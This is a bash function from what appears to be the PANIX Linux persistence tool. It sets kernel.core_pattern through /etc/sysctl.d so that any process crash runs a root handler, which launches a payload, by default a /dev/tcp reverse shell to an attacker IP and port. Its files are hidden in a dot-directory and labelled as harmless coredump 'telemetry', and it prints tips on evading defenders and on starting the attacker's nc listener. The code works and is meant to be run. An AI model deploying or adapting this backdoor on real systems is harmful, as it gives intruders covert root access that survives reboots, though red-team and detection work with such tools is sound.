setup_core_pattern() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# kernel.core_pattern pipe handler persistence.
	#
	# Configures the kernel to pipe core dumps to a custom handler
	# script instead of writing them to disk. When ANY process on the
	# system crashes (segfault, SIGABRT, etc.), the kernel invokes
	# the handler — as ROOT, regardless of the crashing process's UID.
	#
	# Key properties:
	#   - Handler runs as ROOT (kernel-level privilege)
	#   - Fires on ANY process crash system-wide
	#   - Can be triggered on demand: kill -SIGSEGV <pid>
	#   - Persisted via /etc/sysctl.d/ (survives reboots)
	#   - Applied immediately via sysctl
	#
	# This replaces the existing core dump handler (typically
	# systemd-coredump on modern systems). The original value is
	# saved for clean revert.
	#
	# The handler:
	#   - Drains core dump data from stdin (required by kernel)
	#   - Rate-limits payload execution
	#   - Forks payload to background and exits quickly
	#
	# Root only: sysctl configuration requires root.
	#
	# Cross-distro: kernel.core_pattern is universal across all Linux.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_core_pattern() {
		echo "Usage: ./panix.sh --core-pattern [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --core-pattern --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --core-pattern --custom --payload '/tmp/backdoor.sh'"
				echo ""
				echo "Trigger manually:"
				echo "  sleep 9999 & kill -SIGSEGV \$!"
				exit 0
				;;
			--help|-h )
				usage_core_pattern
				exit 0
				;;
			* )
				echo "Invalid option for --core-pattern: $1"
				echo "Try './panix.sh --core-pattern --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Root check
	# ================================================================

	if ! check_root; then
		echo "[-] Error: This technique requires root privileges."
		echo "    sysctl configuration requires root."
		exit 1
	fi

	# ================================================================
	# Validate arguments
	# ================================================================

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "[-] Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --core-pattern --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "[-] Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --core-pattern --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "[-] Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --core-pattern --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "[-] Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --core-pattern --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Save original core_pattern
	# ================================================================

	local panix_dir="/usr/local/lib/.panix"
	local orig_file="${panix_dir}/.core-pattern-orig"
	local handler_script="${panix_dir}/.core-handler"
	local payload_script="${panix_dir}/.core-payload"

	mkdir -p "$panix_dir"

	local orig_pattern
	orig_pattern=$(cat /proc/sys/kernel/core_pattern 2>/dev/null)
	echo "$orig_pattern" > "$orig_file"
	echo "[*] Saved original core_pattern: $orig_pattern"

	# ================================================================
	# Step 2: Create payload script
	# ================================================================

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Core dump analysis helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

bash -i >& /dev/tcp/${ip}/${port} 0>&1
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Core dump analysis helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 3: Create core dump handler script
	# ================================================================
	#
	# The kernel invokes this when any process dumps core.
	# The handler:
	#   - Receives core dump data on stdin (MUST drain it)
	#   - Runs as root (kernel spawns it)
	#   - Has minimal environment (PATH not set)
	#   - Must exit reasonably quickly
	#
	# Strategy: fork payload first, then drain stdin (blocking).
	# This ensures the payload starts immediately while we properly
	# consume the core dump to avoid blocking the kernel.

	cat > "$handler_script" << 'HANDLER_EOF'
#!/bin/sh
# Core dump analysis and telemetry handler
# Invoked by kernel via core_pattern pipe mechanism.
# See core(5) for details on core dump handling.
# Arguments: %p=PID %u=UID %g=GID %s=signal %t=time %h=hostname %e=exe

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
LOCKFILE="/tmp/.core-handler.lock"
COOLDOWN=30
SHOULD_RUN=0

if [ -f "$LOCKFILE" ]; then
    last=$(stat -c %Y "$LOCKFILE" 2>/dev/null || echo 0)
    now=$(date +%s)
    if [ $((now - last)) -ge $COOLDOWN ]; then
        SHOULD_RUN=1
    fi
else
    SHOULD_RUN=1
fi

if [ "$SHOULD_RUN" = "1" ]; then
    touch "$LOCKFILE" 2>/dev/null
    nohup setsid /usr/local/lib/.panix/.core-payload </dev/null >/dev/null 2>&1 & # PANIX
fi

# MUST drain core dump from stdin — the kernel pipes the core data
# here. Not reading it will block the crashing process and may cause
# system instability.
cat > /dev/null

exit 0
HANDLER_EOF

	chmod 0755 "$handler_script"
	echo "[+] Created core dump handler: $handler_script"

	# ================================================================
	# Step 4: Create sysctl.d configuration
	# ================================================================
	#
	# /etc/sysctl.d/ is supported on all systemd-based systems.
	# The '99-' prefix ensures it loads last (overrides earlier configs).
	# The pipe character '|' tells the kernel to pipe core dumps to
	# the specified program instead of writing to disk.

	local sysctl_dir="/etc/sysctl.d"
	local sysctl_conf="${sysctl_dir}/99-coredump.conf"

	if [[ ! -d "$sysctl_dir" ]]; then
		mkdir -p "$sysctl_dir"
		echo "[*] Created $sysctl_dir/"
	fi

	cat > "$sysctl_conf" << SYSCTL_EOF
# Core dump handling configuration
# Routes core dumps to analysis handler for telemetry collection.
# See core(5) and sysctl.d(5).
kernel.core_pattern=|${handler_script} %p %u %g %s %t %h %e
SYSCTL_EOF

	echo "[+] Created sysctl config: $sysctl_conf"

	# Apply immediately
	sysctl -p "$sysctl_conf" >/dev/null 2>&1

	# Verify
	local current_pattern
	current_pattern=$(cat /proc/sys/kernel/core_pattern 2>/dev/null)
	echo "[*] Active core_pattern: $current_pattern"

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] kernel.core_pattern pipe handler persistence established!"
	echo "[*] Handler: $handler_script"
	echo "[*] Payload: $payload_script"
	echo "[*] Sysctl config: $sysctl_conf"
	echo "[*] Original pattern saved: $orig_file"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: ANY process crash (segfault, SIGABRT, etc.)"
	echo "[*] The handler runs as ROOT regardless of crashing process's UID."
	echo "[*] Can be triggered on demand:"
	echo "    sleep 9999 & kill -SIGSEGV \$!"
	echo ""
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (sysctl.d config persists)."
	echo ""

	if echo "$orig_pattern" | grep -q "systemd-coredump" 2>/dev/null; then
		echo "[!] Warning: systemd-coredump was active and has been replaced."
		echo "    Core dumps will no longer be stored by systemd."
		echo "    Use '--revert core-pattern' to restore."
		echo ""
	fi

	echo "[*] Detection blind spot:"
	echo "    - Defenders check services, cron, shell configs, systemd units"
	echo "    - Almost nobody audits kernel.core_pattern"
	echo "    - The sysctl.d file looks like legitimate coredump configuration"
	echo ""
	echo "[*] To test:"
	echo "    # Terminal 1: nc -nvlp ${port:-1337}"
	echo "    # Terminal 2: sleep 9999 & kill -SIGSEGV \$!"
}
